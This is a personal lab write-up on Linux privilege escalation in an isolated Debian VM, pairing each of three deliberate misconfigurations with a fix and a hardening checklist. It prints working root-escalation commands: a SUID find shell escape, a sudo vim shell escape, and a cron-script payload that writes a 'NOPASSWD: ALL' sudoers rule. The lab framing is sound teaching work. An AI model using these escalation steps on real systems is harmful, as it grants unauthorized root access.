# Linux Privilege Escalation Basics: SUID, `sudoers`, and Cron Abuse

**Author:** Dinesh  
**Category:** Pentest / Red & Blue Team  
**Environment:** Debian 13 VM (QEMU/libvirt), `find`, `vim`, `cron`

---

## Goal

Deliberately introduce three classic Linux privilege escalation misconfigurations on an isolated VM, enumerate and exploit each one from an unprivileged user account (`lowpriv`) to achieve `root`, and then remediate and verify each fix.

## Environment

| Component | Detail |
|---|---|
| Target | Debian 13 (`linux-victim`, IP `192.168.122.44`), built on the Lab 3 hardened + `nftables` snapshot |
| Admin Account | `analyst` (sudo-capable account used only for setup and remediation) |
| Attacker Account | `lowpriv` (`uid=1002`, standard unprivileged user with no `sudo` group membership) |
| Reference | [GTFOBins](https://gtfobins.org) for standard Unix binary privilege-escalation techniques |

## Baseline Unprivileged Account

Created a dedicated unprivileged account (`lowpriv`) and switched into it to perform all enumeration and exploitation steps without relying on `analyst`:

```bash
id
```

![Lowpriv baseline unprivileged identity](screenshots/lab4p1-lowpriv-baseline.png)

`uid=1002(lowpriv) gid=1002(lowpriv) groups=1002(lowpriv),100(users)` - zero administrative privileges.

---

## Misconfiguration #1: Dangerous SUID Binary (`find_suid`)

### Setup (Admin)
Copied `/usr/bin/find` to `/usr/local/bin/find_suid` and set the SUID bit (`u+s`), causing the kernel to execute the binary with its owner's (`root`) effective privileges regardless of who runs it:

```bash
sudo cp /usr/bin/find /usr/local/bin/find_suid
sudo chmod u+s /usr/local/bin/find_suid
```

### Enumeration & Exploitation (`lowpriv`)
Searched the filesystem for all files with the SUID permission bit (`-perm -4000`):

```bash
find / -perm -4000 -type f 2>/dev/null
```

Alongside standard system SUID binaries (`passwd`, `sudo`, `su`, `mount`), `/usr/local/bin/find_suid` stood out immediately as a non-standard binary in `/usr/local/bin/`. Using the [GTFOBins `find` SUID](https://gtfobins.org) technique, spawned a shell with `-p` so `/bin/sh` preserves the effective UID (`euid=0`) instead of dropping privileges:

```bash
/usr/local/bin/find_suid . -exec /bin/sh -p \; -quit
id
```

![SUID enumeration and root shell via find_suid](screenshots/lab4p2-suid-exploit.png)

`id` confirmed `euid=0(root)`.

### Remediation & Verification
Stripped the SUID bit and deleted the custom binary (`sudo chmod u-s /usr/local/bin/find_suid && sudo rm /usr/local/bin/find_suid`), then re-ran SUID enumeration as `lowpriv`:

```bash
find / -perm -4000 -type f 2>/dev/null
```

![SUID enumeration after removing find_suid](screenshots/lab4p3-suid-fixed.png)

`/usr/local/bin/find_suid` is completely gone, leaving only expected OS binaries.

---

## Misconfiguration #2: Over-Permissive `sudoers` Rule (`NOPASSWD: /usr/bin/vim`)

### Setup (Admin)
Added a rule via `sudo visudo` allowing `lowpriv` to run `/usr/bin/vim` as `root` without entering a password:

```text
lowpriv ALL=(ALL) NOPASSWD: /usr/bin/vim
```

### Enumeration & Exploitation (`lowpriv`)
Checked allowed `sudo` commands with `sudo -l`, which revealed `(ALL) NOPASSWD: /usr/bin/vim`. Following the [GTFOBins `vim` sudo](https://gtfobins.org) technique, used Vim's `:!` command execution feature to spawn a full root shell:

```bash
sudo -l
sudo vim -c ':!/bin/sh'
id
```

![Sudoers enumeration and full root shell via vim](screenshots/lab4p4-sudo-vim-exploit.png)

`id` confirmed full root privileges (`uid=0(root) gid=0(root) groups=0(root)`).

### Remediation & Verification
Removed the `lowpriv` entry from `/etc/sudoers` using `sudo visudo`, then re-tested `sudo -l` as `lowpriv`:

```bash
sudo -l
```

![Sudoers check denied after remediation](screenshots/lab4p5-sudo-vim-fixed.png)

`Sorry, user lowpriv may not run sudo on linux-victim.`

---

## Misconfiguration #3: Writable Root Cron Script (`/opt/scripts/cleanup.sh`)

### Setup (Admin)
Created `/opt/scripts/cleanup.sh`, scheduled `/etc/crontab` to execute it every minute as `root`, and mistakenly assigned file ownership (`chown lowpriv:lowpriv`) to `lowpriv`.

### Enumeration & Exploitation (`lowpriv`)
Inspecting `/etc/crontab` and the target script's permissions showed a classic privilege boundary mismatch - `root` executes `/opt/scripts/cleanup.sh` every minute, yet `lowpriv` had full write permissions (`-rwxr-xr-x 1 lowpriv lowpriv`):

```bash
cat /etc/crontab
ls -la /opt/scripts/cleanup.sh
```

*(Note: on Debian 13, copying `/bin/bash` or `/bin/sh` to `/tmp` with `u+s` did not preserve `euid=0` due to modern Debian shell/filesystem protections, so I updated the payload to drop a `sudoers.d` rule instead.)* Overwrote `/opt/scripts/cleanup.sh` to grant `lowpriv` full `sudo` rights on the next cron execution:

```bash
cat > /opt/scripts/cleanup.sh << 'EOF'
#!/bin/bash
echo "lowpriv ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/lowpriv
chmod 440 /etc/sudoers.d/lowpriv
EOF
```

After waiting for the next minute tick, `sudo -l` showed `(ALL) NOPASSWD: ALL` and `sudo su -` escalated directly to `root`:

```bash
sudo -l
sudo su -
id
```

![Writable cron script exploitation to full root](screenshots/lab4p6-cron-exploit.png)

`id` confirmed `uid=0(root) gid=0(root) groups=0(root)`.

### Remediation & Verification
Reassigned script ownership to `root:root`, restricted permissions to `700` (`-rwx------`), and removed the injected `/etc/sudoers.d/lowpriv` file. Re-testing as `lowpriv` confirmed write access was revoked:

```bash
ls -la /opt/scripts/cleanup.sh
echo "# test" >> /opt/scripts/cleanup.sh
```

![Cron script locked down to root with permission denied for lowpriv](screenshots/lab4p7-cron-fixed.png)

`Permission denied`. Afterward, removed `lowpriv`, cleaned `/etc/crontab`, and reverted the VM back to the clean `lab3-firewalled` snapshot.

---

## Sysadmin Remediation Checklist

| Vector | Audit Command | Hardening Fix |
|---|---|---|
| Unexpected SUID binaries | `find / -perm -4000 -type f 2>/dev/null` | Strip SUID (`chmod u-s <file>`) or remove unauthorized binaries |
| Interactive binaries in `sudoers` | `sudo -l` / `visudo` | Never grant `NOPASSWD` on editors, pagers, or interpreters (`vim`, `less`, `find`, `python`, `awk`) |
| Writable scheduled scripts | Check `/etc/crontab`, `/etc/cron.*`, and systemd timers | Ensure root-executed scripts and parent directories are owned by `root:root` with `700` or `755` permissions |

## What I Learned

- **Baseline SUID familiarity matters:** `find / -perm -4000` always returns ~10-15 legitimate OS binaries; spotting privilege escalation paths requires knowing what belongs on a clean Debian install versus an anomaly in `/usr/local/bin` or `/opt`.
- **Any interactive binary in `sudoers` equals root:** allowing `vim` (or similar GTFOBins tools) under `sudo` is effectively identical to granting `ALL` because shell escapes run inside the elevated context.
- **OS-specific defenses affect classic payloads:** Debian 13 prevented a SUID `/tmp/rootsh` shell from retaining `euid=0`, demonstrating why understanding alternative post-exploitation primitives (like `/etc/sudoers.d/`) is important when testing real systems.
- **Always revert lab snapshots after intentional misconfigurations:** rolling back to `lab3-firewalled` guarantees no leftover SUID binaries, cron hooks, or test users remain on the VM.

---

*Note: source/target IPs and usernames in this writeup are from an isolated personal lab network and do not correspond to any production system.*

